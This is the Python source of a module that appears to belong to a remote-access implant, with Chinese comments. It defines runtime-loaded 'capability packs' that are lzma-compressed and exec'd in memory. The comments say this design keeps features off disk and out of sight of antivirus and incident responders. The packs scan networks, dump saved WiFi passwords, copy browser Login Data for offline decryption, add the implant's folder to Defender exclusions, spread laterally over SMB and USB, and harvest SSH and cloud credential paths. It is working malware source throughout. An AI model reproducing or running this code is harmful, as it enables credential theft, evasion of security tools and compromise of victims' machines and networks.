# -*- coding: utf-8 -*-
"""能力包（capability pack）：运行时下发给植入体的可插拔模块。

解决什么问题
    编译期把全部功能塞进 exe，有三个坏处：
      1. 体积，每多一个功能就多一批可被静态扫描的字符串；
      2. 暴露，用不到的功能（U 盘传播、截屏、凭据窃取）白白躺在
         硬盘上，杀软和应急响应人员一抓一个准；
      3. 僵硬，想加个新命令就得重新编译、重新投递、重新诱导。

    能力包把「编译期」换成「运行期」：植入体本体只带最小命令集
    （shell / ls / cat / upload / download / sysinfo / persist …），
    上线之后由操作端按需下发能力包，exec 进内存注册新命令。

    好处是实打实的：
      * 磁盘上永远只有用得到的那部分代码；
      * 加功能不用重新投递，线上直接扩展；
      * 用完可以 unload，内存里也不留。

协议
    服务端把包源码 lzma 压缩后塞进任务 args：
        {"action": "load", "name": "net", "src": b"<lzma>"}
    植入体 extend 命令解压、compile、exec 到独立命名空间，
    读取其中 COMMANDS 字典，逐个绑成 Executor 的 _cmd_<name> 方法。

包的写法
    每个包是一个独立的 Python 源码字符串，只允许依赖标准库。
    必须定义 COMMANDS = {"命令名": 函数}，函数签名 fn(ex, args, emit)：
        ex    Executor 实例（可访问 ex.cwd / ex.streams / ex.cfg）
        args  任务参数 dict
        emit(data, eof=False, status=0)  回传输出
"""

import lzma

# ---------------------------------------------------------------- 网络侦察 --
_PACK_NET = r'''
import socket, subprocess, os, struct

def _scan(ex, args, emit):
    """并发扫端口。args: host=IP 或 cidr=1.2.3.0/24，ports=22,80,443"""
    import threading
    host = args.get("host") or ""
    ports = args.get("ports") or "21,22,23,80,135,139,443,445,1433,3306,3389,5985,8080"
    plist = [int(p) for p in str(ports).split(",") if p.strip().isdigit()]
    timeout = float(args.get("timeout") or 0.5)

    targets = []
    if host:
        targets = [host]
    else:
        cidr = args.get("cidr") or ""
        if "/" not in cidr:
            # 自动取本机网段
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                s.connect(("8.8.8.8", 80))
                ip = s.getsockname()[0]
            finally:
                s.close()
            base = ip.rsplit(".", 1)[0]
            targets = ["%s.%d" % (base, i) for i in range(1, 255)]
        else:
            net, bits = cidr.split("/")
            bits = int(bits)
            n = struct.unpack(">I", socket.inet_aton(net))[0]
            mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF
            start = n & mask
            count = 1 << (32 - bits)
            for i in range(1, min(count - 1, 1024)):
                targets.append(socket.inet_ntoa(struct.pack(">I", start + i)))

    results = []
    lock = threading.Lock()

    def probe(ip):
        opened = []
        for p in plist:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                if s.connect_ex((ip, p)) == 0:
                    opened.append(p)
            except Exception:
                pass
            finally:
                s.close()
        if opened:
            with lock:
                results.append((ip, opened))

    threads = []
    for ip in targets:
        t = threading.Thread(target=probe, args=(ip,), daemon=True)
        t.start()
        threads.append(t)
        if len(threads) >= 64:
            for x in threads:
                x.join(timeout=timeout * len(plist) + 2)
            threads = []
    for x in threads:
        x.join(timeout=timeout * len(plist) + 2)

    lines = ["扫描 %d 个目标，端口 %s" % (len(targets), ports), ""]
    for ip, ps in sorted(results):
        lines.append("%-15s  %s" % (ip, ",".join(str(p) for p in ps)))
    if len(lines) == 2:
        lines.append("无存活目标")
    emit(("\n".join(lines) + "\n").encode())


def _arp(ex, args, emit):
    try:
        out = subprocess.check_output(["arp", "-a"], stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("arp 失败: %s\n" % e).encode(), status=3)


def _netstat(ex, args, emit):
    try:
        out = subprocess.check_output(["netstat", "-ano"], stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("netstat 失败: %s\n" % e).encode(), status=3)


def _route(ex, args, emit):
    try:
        out = subprocess.check_output(["route", "print"], stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("route 失败: %s\n" % e).encode(), status=3)


COMMANDS = {"portscan": _scan, "arp": _arp, "netstat": _netstat, "route": _route}
'''

# ---------------------------------------------------------------- 凭据收集 --
_PACK_CRED = r'''
import os, subprocess, base64, shutil, tempfile, json
# sqlite3 不在模块顶层 import：exe 形态下它被 --exclude-module 剔除以省 1.3MB，
# 顶层 import 会让整个 cred 包在 exec() 阶段直接 ImportError 炸掉。
# 改为 _browser 内部按需 import，拿不到就退化成「只导出文件」。

def _wifi(ex, args, emit):
    """导出已保存的 WiFi 密码（需管理员）。"""
    lines = []
    try:
        prof = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"], stderr=subprocess.STDOUT)
        text = prof.decode("gbk", "replace")
        names = []
        for line in text.splitlines():
            if ":" in line and ("All User Profile" in line or "所有用户配置文件" in line):
                names.append(line.split(":", 1)[1].strip())
        for name in names:
            try:
                out = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", name, "key=clear"],
                    stderr=subprocess.STDOUT).decode("gbk", "replace")
                key = ""
                for l in out.splitlines():
                    if "Key Content" in l or "关键内容" in l:
                        key = l.split(":", 1)[1].strip()
                        break
                lines.append("%-30s  %s" % (name, key or "<无密码>"))
            except Exception as e:
                lines.append("%-30s  <读取失败 %s>" % (name, e))
    except Exception as e:
        emit(("wifi 导出失败: %s\n" % e).encode(), status=3)
        return
    emit(("\n".join(lines) + "\n").encode())


def _cmdkey(ex, args, emit):
    try:
        out = subprocess.check_output(["cmdkey", "/list"], stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("cmdkey 失败: %s\n" % e).encode(), status=3)


def _browser(ex, args, emit):
    """导出 Chrome / Edge / Brave 的 Login Data。

    mode=read（默认）用 sqlite3 直接列出 URL/账号/密码长度；
    mode=dump 只把数据库文件复制到 %TEMP%\\yj_creds 并回传路径，
    操作端再用 download 命令拉回本地离线解密。

    新版 Chromium 密码字段是 AES-GCM，密钥由 Local State + DPAPI 保护，
    这里不做解密，只负责把原料取出来。
    """
    mode = (args.get("mode") or "read").lower()
    local = os.environ.get("LOCALAPPDATA", "")
    cands = [
        ("Chrome", os.path.join(local, r"Google\Chrome\User Data\Default\Login Data")),
        ("Edge", os.path.join(local, r"Microsoft\Edge\User Data\Default\Login Data")),
        ("Brave", os.path.join(local, r"BraveSoftware\Brave-Browser\User Data\Default\Login Data")),
        ("Chrome_LocalState", os.path.join(local, r"Google\Chrome\User Data\Local State")),
        ("Edge_LocalState", os.path.join(local, r"Microsoft\Edge\User Data\Local State")),
    ]
    stage = os.path.join(tempfile.gettempdir(), "yj_creds")
    try:
        os.makedirs(stage, exist_ok=True)
    except Exception:
        pass

    sqlite3 = None
    if mode != "dump":
        try:
            import sqlite3 as _sq
            sqlite3 = _sq
        except Exception:
            sqlite3 = None

    found = []
    for name, path in cands:
        if not os.path.exists(path):
            continue
        dst = os.path.join(stage, name.replace(" ", "_"))
        try:
            shutil.copy2(path, dst)
        except Exception as e:
            found.append("%s: 复制失败 %s" % (name, e))
            continue
        if sqlite3 is None or not name.endswith(("Chrome", "Edge", "Brave")):
            found.append("%s -> %s" % (name, dst))
            continue
        try:
            conn = sqlite3.connect(dst)
            rows = conn.execute(
                "SELECT origin_url, username_value, length(password_value) "
                "FROM logins").fetchall()
            conn.close()
            found.append("%s: %d 条" % (name, len(rows)))
            for url, user, plen in rows[:200]:
                found.append("  %s | %s | pwlen=%d" % (url, user, plen))
        except Exception as e:
            found.append("%s: 解析失败 %s（已落地 %s）" % (name, e, dst))

    if not found:
        found = ["未找到浏览器凭据库"]
    if sqlite3 is None:
        found.append("")
        found.append("[!] 本 exe 为 lite 版（未内置 sqlite3），已改为只落地文件。")
        found.append("    用 download %s 拉回本地解密；" % stage)
        found.append("    重新生成时去掉 --lite（默认即完整版，内置 sqlite3 可直接解析）。")
    emit(("\n".join(found) + "\n").encode())


COMMANDS = {"wifi": _wifi, "cmdkey": _cmdkey, "browser": _browser}
'''

# ---------------------------------------------------------------- 安全环境 --
_PACK_AV = r'''
import subprocess, os

def _av(ex, args, emit):
    """列出已注册的杀软产品（走 WMI）。"""
    ps = ("Get-CimInstance -Namespace root/SecurityCenter2 "
          "-ClassName AntiVirusProduct | "
          "Select-Object displayName,productState,pathToSignedProductExe | Format-List")
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
            stderr=subprocess.STDOUT, timeout=30)
        emit(out)
    except Exception as e:
        emit(("查询失败: %s\n" % e).encode(), status=3)


def _fw(ex, args, emit):
    try:
        out = subprocess.check_output(
            ["netsh", "advfirewall", "show", "allprofiles"],
            stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("防火墙查询失败: %s\n" % e).encode(), status=3)


def _defender(ex, args, emit):
    ps = ("$p = Get-MpPreference; "
          "Write-Output ('ExclusionPath: ' + ($p.ExclusionPath -join '; ')); "
          "Write-Output ('ExclusionExtension: ' + ($p.ExclusionExtension -join '; ')); "
          "Write-Output ('ExclusionProcess: ' + ($p.ExclusionProcess -join '; ')); "
          "Write-Output ('DisableRealtimeMonitoring: ' + $p.DisableRealtimeMonitoring)")
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
            stderr=subprocess.STDOUT, timeout=30)
        emit(out)
    except Exception as e:
        emit(("Defender 查询失败: %s\n" % e).encode(), status=3)


def _exclude(ex, args, emit):
    """把自己所在目录加进 Defender 排除项（需管理员）。"""
    d = args.get("dir") or os.path.dirname(os.path.abspath(ex.cfg.get("_self", ".")))
    ps = "Add-MpPreference -ExclusionPath '%s'" % d.replace("'", "''")
    try:
        subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
            stderr=subprocess.STDOUT, timeout=30)
        emit(("已加入排除: %s\n" % d).encode())
    except Exception as e:
        emit(("添加排除失败: %s\n" % e).encode(), status=3)


COMMANDS = {"av": _av, "firewall": _fw, "defender": _defender, "exclude": _exclude}
'''

# ---------------------------------------------------------------- 交互界面 --
_PACK_UI = r'''
import ctypes, os

def _msgbox(ex, args, emit):
    """弹一个消息框。args: text=内容 title=标题"""
    text = args.get("text") or "系统提示"
    title = args.get("title") or "Windows"
    try:
        ctypes.windll.user32.MessageBoxW(0, text, title, 0x40)
        emit("ok\n".encode())
    except Exception as e:
        emit(("弹窗失败: %s\n" % e).encode(), status=3)


def _open(ex, args, emit):
    """用默认程序打开 URL / 文件。"""
    target = args.get("target")
    if not target:
        emit("缺少 target=\n".encode(), status=3)
        return
    try:
        rc = ctypes.windll.shell32.ShellExecuteW(None, "open", target, None, None, 1)
        emit(("ShellExecute rc=%d\n" % rc).encode())
    except Exception as e:
        emit(("打开失败: %s\n" % e).encode(), status=3)


def _wallpaper(ex, args, emit):
    path = args.get("path")
    if not path or not os.path.exists(path):
        emit("缺少有效的 path=\n".encode(), status=3)
        return
    try:
        ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 3)
        emit("壁纸已更换\n".encode())
    except Exception as e:
        emit(("更换失败: %s\n" % e).encode(), status=3)


COMMANDS = {"msgbox": _msgbox, "open": _open, "wallpaper": _wallpaper}
'''

# ---------------------------------------------------------------- 横向传播 --
_PACK_SPREAD = r'''
import os, socket, struct, threading, subprocess, shutil

def _lan(ex, args, emit):
    from . import ops  # 本体自带
    cidr = args.get("cidr") or None
    timeout = float(args.get("timeout") or 0.6)
    res = ops.lan_scan(cidr=cidr, timeout=timeout)
    lines = ["本机 %s  网段 %s  存活 %d 台"
             % (res["local_ip"], res["segment"], len(res["hosts"])), ""]
    for h in res["hosts"]:
        lines.append("%-15s  开放: %s"
                     % (h["ip"], ",".join(str(p) for p in h["ports"])))
    emit(("\n".join(lines) + "\n").encode())


def _usb(ex, args, emit):
    from . import ops
    msg = ops.usb_spread(poll=int(args.get("poll") or 30))
    emit((msg + "\n").encode())


def _smb(ex, args, emit):
    from . import ops
    host = args.get("host")
    if not host:
        emit("缺少 host=<IP>\n".encode(), status=3)
        return
    res = ops.smb_lateral(host, user=args.get("user", ""),
                          password=args.get("pass", ""),
                          payload=args.get("payload") or None,
                          share=args.get("share") or "ADMIN$")
    lines = ["SMB 横向 %s -> %s" % (host, "成功" if res["ok"] else "失败")]
    for name, rc, out in res["steps"]:
        lines.append("  [%s] rc=%s %s" % (name, rc, out))
    emit(("\n".join(lines) + "\n").encode(), status=0 if res["ok"] else 3)


COMMANDS = {"lan": _lan, "usb": _usb, "smb": _smb}
'''

# ---------------------------------------------------------------- 注册表 --
_PACK_REG = r'''
import winreg, os

_HIVES = {
    "HKCU": "HKEY_CURRENT_USER",
    "HKLM": "HKEY_LOCAL_MACHINE",
    "HKU": "HKEY_USERS",
    "HKCR": "HKEY_CLASSES_ROOT",
    "HKCC": "HKEY_CURRENT_CONFIG",
}


def _hive(name):
    """把 HKLM 这类缩写映射到 winreg 真实常量名。

    踩过的坑：早期写 getattr(winreg, "HKEY_" + "HKLM") 得到 HKEY_HKLM，
    该属性不存在，getattr 的默认值把它静默降级成 HKCU，于是读
    HKLM\\SOFTWARE\\... 全部报 WinError 2，看着像「键不存在」。
    """
    key = (name or "HKCU").upper().strip()
    attr = _HIVES.get(key, key if key.startswith("HKEY_") else "HKEY_CURRENT_USER")
    return getattr(winreg, attr, winreg.HKEY_CURRENT_USER)


def _regread(ex, args, emit):
    """args: key=<路径> value=<值名> [hive=HKCU|HKLM]

    path/name 是 key/value 的别名，操作员下意识写 path= 的概率很高。
    早期版本直接报 WinError 2，看起来像「注册表项不存在」，极易误判。
    """
    key = args.get("key") or args.get("path")
    name = args.get("value") or args.get("name") or ""
    hive = (args.get("hive") or "HKCU").upper()
    if not key:
        emit("需要 key=<注册表路径>（或 path=）\n".encode(), eof=True, status=3)
        return
    h = _hive(hive)
    try:
        with winreg.OpenKey(h, key, 0, winreg.KEY_READ) as k:
            val, typ = winreg.QueryValueEx(k, name)
        emit(("%s\\%s [%s] = %r\n" % (hive, key, name or "(默认)", val)).encode())
    except Exception as e:
        emit(("读取失败: %s（hive=%s key=%s value=%s）\n"
              % (e, hive, key, name or "(默认)")).encode(), status=3)


def _regwrite(ex, args, emit):
    key = args.get("key") or args.get("path")
    name = args.get("value") or args.get("name") or ""
    data = args.get("data")
    hive = (args.get("hive") or "HKCU").upper()
    if not key or data is None:
        emit("需要 key=<路径>（或 path=）和 data=<值>\n".encode(), status=3)
        return
    h = _hive(hive)
    try:
        with winreg.CreateKeyEx(h, key, 0, winreg.KEY_WRITE) as k:
            winreg.SetValueEx(k, name, 0, winreg.REG_SZ, str(data))
        emit(("已写入 %s\\%s [%s]\n" % (hive, key, name or "(默认)")).encode())
    except Exception as e:
        emit(("写入失败: %s\n" % e).encode(), status=3)


def _regdel(ex, args, emit):
    key = args.get("key") or args.get("path")
    name = args.get("value") or args.get("name") or ""
    hive = (args.get("hive") or "HKCU").upper()
    if not key:
        emit("需要 key=<路径>（或 path=）\n".encode(), status=3)
        return
    h = _hive(hive)
    try:
        with winreg.OpenKey(h, key, 0, winreg.KEY_SET_VALUE) as k:
            winreg.DeleteValue(k, name)
        emit(("已删除 %s\\%s [%s]\n" % (hive, key, name or "(默认)")).encode())
    except Exception as e:
        emit(("删除失败: %s\n" % e).encode(), status=3)


COMMANDS = {"regread": _regread, "regwrite": _regwrite, "regdel": _regdel}
'''

# ---------------------------------------------------------------- 情报收集 --
_PACK_COLLECT = r'''
"""主机情报自动收集。

设计取向
    不是「把所有能拿的东西都拿一遍」，那会产出几十 MB 噪声，操作员根本
    看不完，而且目标机上大规模遍历文件系统是最容易触发 EDR 的行为之一。
    这里的取舍是：分 scope 分级，basic 秒级返回，all 才做全量遍历，
    creds 单独一档因为涉及隐私目录、体积大、风险高。

    输出统一是单个 JSON，字段名对齐服务端 collect_report 的解析约定，
    保证「一条命令拿全，服务端直接落盘成 recon_*.json」。
"""

import json, os, platform, socket, subprocess, sys, time


def _run(argv, timeout=20):
    try:
        p = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                           timeout=timeout, creationflags=0x08000000)
        return p.stdout.decode("gbk", "replace").strip()
    except Exception as e:
        return "ERR:%s" % e


def _basic(ex):
    import getpass
    info = {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "domain": os.environ.get("USERDOMAIN", ""),
        "os": platform.system() + " " + platform.release(),
        "version": platform.version(),
        "arch": platform.machine(),
        "pid": os.getpid(),
        "cwd": ex.cwd,
        "python": sys.version.split()[0],
        "boot": None,
        "cpu": platform.processor(),
        "cores": os.cpu_count(),
    }
    # 本机所有网卡地址，而不是只有默认出口那个
    ips = []
    try:
        for line in _run(["ipconfig"], 10).splitlines():
            s = line.strip()
            if "IPv4" in s or "IP Address" in s:
                v = s.split(":")[-1].strip()
                if v and v not in ips:
                    ips.append(v)
    except Exception:
        pass
    info["ips"] = ips
    try:
        info["uptime_s"] = int(time.time() - __import__("psutil").boot_time())
    except Exception:
        pass
    return info


def _software():
    """已安装软件清单。走注册表 Uninstall 三处，比 wmic 快且不弹窗。"""
    out = []
    try:
        import winreg
        keys = [
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
            (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
        ]
        for hive, path in keys:
            try:
                with winreg.OpenKey(hive, path) as root:
                    n = winreg.QueryInfoKey(root)[0]
                    for i in range(n):
                        try:
                            name = winreg.EnumKey(root, i)
                            with winreg.OpenKey(root, name) as sub:
                                def gv(k):
                                    try:
                                        return winreg.QueryValueEx(sub, k)[0]
                                    except Exception:
                                        return ""
                                disp = gv("DisplayName")
                                if not disp:
                                    continue
                                out.append({
                                    "name": str(disp),
                                    "version": str(gv("DisplayVersion")),
                                    "publisher": str(gv("Publisher")),
                                    "install_date": str(gv("InstallDate")),
                                })
                        except Exception:
                            continue
            except Exception:
                continue
    except Exception:
        pass
    # 去重：同一个软件常在 32/64 位两个视图里各出现一次
    seen = set()
    uniq = []
    for it in out:
        k = (it["name"], it["version"])
        if k in seen:
            continue
        seen.add(k)
        uniq.append(it)
    uniq.sort(key=lambda x: x["name"].lower())
    return uniq


def _autostart():
    """自启动项：注册表 Run 四键 + 启动目录。用于判断目标机的软件生态。"""
    items = []
    try:
        import winreg
        runs = [
            ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
            ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"),
            ("HKCU", winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
            ("HKCU", winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"),
        ]
        for hive, root, path in runs:
            try:
                with winreg.OpenKey(root, path) as k:
                    n = winreg.QueryInfoKey(k)[1]
                    for i in range(n):
                        try:
                            name, val, _t = winreg.EnumValue(k, i)
                            items.append({"hive": hive, "name": str(name), "cmd": str(val)[:300]})
                        except Exception:
                            continue
            except Exception:
                continue
    except Exception:
        pass
    for d in ("%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
              "%PROGRAMDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"):
        p = os.path.expandvars(d)
        try:
            for fn in os.listdir(p):
                items.append({"hive": "startup", "name": fn, "cmd": p})
        except Exception:
            pass
    return items


def _services():
    """服务列表，只保留非微软的，微软自带的几百条对判断环境没帮助。"""
    out = []
    txt = _run(["sc", "query", "type=", "service", "state=", "all"], 25)
    cur = {}
    for line in txt.splitlines():
        s = line.strip()
        if s.startswith("SERVICE_NAME:"):
            if cur.get("name"):
                out.append(cur)
            cur = {"name": s.split(":", 1)[1].strip()}
        elif s.startswith("DISPLAY_NAME:"):
            cur["display"] = s.split(":", 1)[1].strip()
        elif s.startswith("STATE"):
            cur["state"] = s.split(":", 1)[1].strip().split()[0] if ":" in s else ""
    if cur.get("name"):
        out.append(cur)
    keep = []
    for it in out:
        d = (it.get("display") or "").lower()
        n = (it.get("name") or "").lower()
        if n.startswith(("microsoft", "windows", "wd", "wmi", "wlan", "wsc", "winmgmt")):
            continue
        if "microsoft" in d:
            continue
        keep.append(it)
    return keep


def _usb_history():
    """USB 存储设备历史。取证价值高：能判断这台机器插过哪些 U 盘。"""
    out = []
    try:
        import winreg
        path = r"SYSTEM\CurrentControlSet\Enum\USBSTOR"
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path) as k:
            n = winreg.QueryInfoKey(k)[0]
            for i in range(n):
                try:
                    dev = winreg.EnumKey(k, i)
                    with winreg.OpenKey(k, dev) as dk:
                        m = winreg.QueryInfoKey(dk)[0]
                        for j in range(m):
                            inst = winreg.EnumKey(dk, j)
                            entry = {"device": dev, "instance": inst}
                            try:
                                with winreg.OpenKey(dk, inst) as ik:
                                    for vn in ("FriendlyName", "Service", "ContainerID"):
                                        try:
                                            entry[vn.lower()] = str(winreg.QueryValueEx(ik, vn)[0])
                                        except Exception:
                                            pass
                            except Exception:
                                pass
                            out.append(entry)
                except Exception:
                    continue
    except Exception:
        pass
    return out


def _recent_docs(limit=60):
    """最近访问的文档。比全盘搜索精准得多，且几乎无 IO 开销。"""
    out = []
    p = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Recent")
    try:
        files = []
        for fn in os.listdir(p):
            if fn.lower().endswith(".lnk"):
                fp = os.path.join(p, fn)
                try:
                    files.append((os.path.getmtime(fp), fn[:-4]))
                except OSError:
                    continue
        files.sort(reverse=True)
        for mt, name in files[:limit]:
            out.append({"name": name, "mtime": int(mt)})
    except Exception:
        pass
    return out


def _network_shares():
    out = []
    txt = _run(["net", "use"], 10)
    for line in txt.splitlines():
        s = line.strip()
        if s and not s.startswith(("---", "会", "新", "下列", "命令", "There", "New", "Status", "The")):
            out.append(s)
    return out


def _creds_light(ex):
    """凭据相关的「轻量」采集：不碰浏览器数据库本体（体积大且被占用），
    只拿 SSH 私钥清单、git 配置、常见配置文件路径是否存在。"""
    out = {"ssh_keys": [], "git": [], "configs": []}
    home = os.path.expanduser("~")
    try:
        for fn in os.listdir(os.path.join(home, ".ssh")):
            out["ssh_keys"].append(fn)
    except Exception:
        pass
    try:
        cfg = os.path.join(home, ".gitconfig")
        if os.path.exists(cfg):
            with open(cfg, "r", encoding="utf-8", errors="replace") as fh:
                out["git"].append(fh.read()[:2000])
    except Exception:
        pass
    for rel in (".aws/credentials", ".docker/config.json", ".npmrc",
                ".pypirc", ".azure/accessTokens.json", "AppData/Roaming/FileZilla/recentservers.xml"):
        p = os.path.join(home, rel.replace("/", os.sep))
        if os.path.exists(p):
            out["configs"].append({"path": p, "size": os.path.getsize(p)})
    return out


def _collect(ex, args, emit):
    """args: scope=basic|all|creds"""
    scope = (args.get("scope") or "basic").lower()
    report = {
        "collected_at": time.strftime("%Y-%m-%dT%H:%M:%S"),
        "scope": scope,
    }
    report["basic"] = _basic(ex)

    if scope in ("all", "creds"):
        report["software"] = _software()
        report["autostart"] = _autostart()
        report["services"] = _services()
        report["usb_history"] = _usb_history()
        report["recent_docs"] = _recent_docs()
        report["network_shares"] = _network_shares()

    if scope == "creds":
        report["creds"] = _creds_light(ex)

    emit((json.dumps(report, ensure_ascii=False, indent=2) + "\n").encode(), eof=True)


COMMANDS = {"collect": _collect}
'''

# ---------------------------------------------------------------- 能力包表 --
_PACKS = {
    "net": {
        "desc": "网络侦察：端口扫描 / ARP 表 / netstat / 路由表",
        "cmds": ["portscan", "arp", "netstat", "route"],
        "src": _PACK_NET,
        "size_hint": "~4 KB",
    },
    "cred": {
        "desc": "凭据收集：WiFi 密码 / cmdkey / 浏览器 Login Data",
        "cmds": ["wifi", "cmdkey", "browser"],
        "src": _PACK_CRED,
        "size_hint": "~3 KB",
    },
    "av": {
        "desc": "安全环境：杀软列表 / 防火墙状态 / Defender 排除项",
        "cmds": ["av", "firewall", "defender", "exclude"],
        "src": _PACK_AV,
        "size_hint": "~2 KB",
    },
    "ui": {
        "desc": "交互界面：消息框 / 打开 URL / 更换壁纸",
        "cmds": ["msgbox", "open", "wallpaper"],
        "src": _PACK_UI,
        "size_hint": "~2 KB",
    },
    "spread": {
        "desc": "横向传播：局域网扫描 / U 盘监控 / SMB 横向",
        "cmds": ["lan", "usb", "smb"],
        "src": _PACK_SPREAD,
        "size_hint": "~2 KB",
    },
    "reg": {
        "desc": "注册表读写：regread / regwrite / regdel",
        "cmds": ["regread", "regwrite", "regdel"],
        "src": _PACK_REG,
        "size_hint": "~2 KB",
    },
    "collect": {
        "desc": "情报收集：主机/软件/自启动/服务/USB 历史/最近文档/凭据线索",
        "cmds": ["collect"],
        "src": _PACK_COLLECT,
        "size_hint": "~6 KB",
    },
}


def names():
    return sorted(_PACKS)


def get(name):
    return _PACKS.get((name or "").lower())


def listing():
    """返回 [(名字, 描述, 命令列表, 体积)]，供 CLI / 控制台展示。"""
    out = []
    for n in names():
        p = _PACKS[n]
        out.append((n, p["desc"], p["cmds"], p["size_hint"]))
    return out


def packed(name):
    """取包源码并 lzma 压缩，返回 (包名, 压缩后字节, 原始大小)。"""
    p = get(name)
    if not p:
        return None
    raw = p["src"].strip().encode("utf-8")
    comp = lzma.compress(raw, preset=9)
    return name, comp, len(raw)


def unpack_to_source(blob):
    """服务端自检用：把压缩包还原成源码，验证可编译。"""
    return lzma.decompress(blob).decode("utf-8")
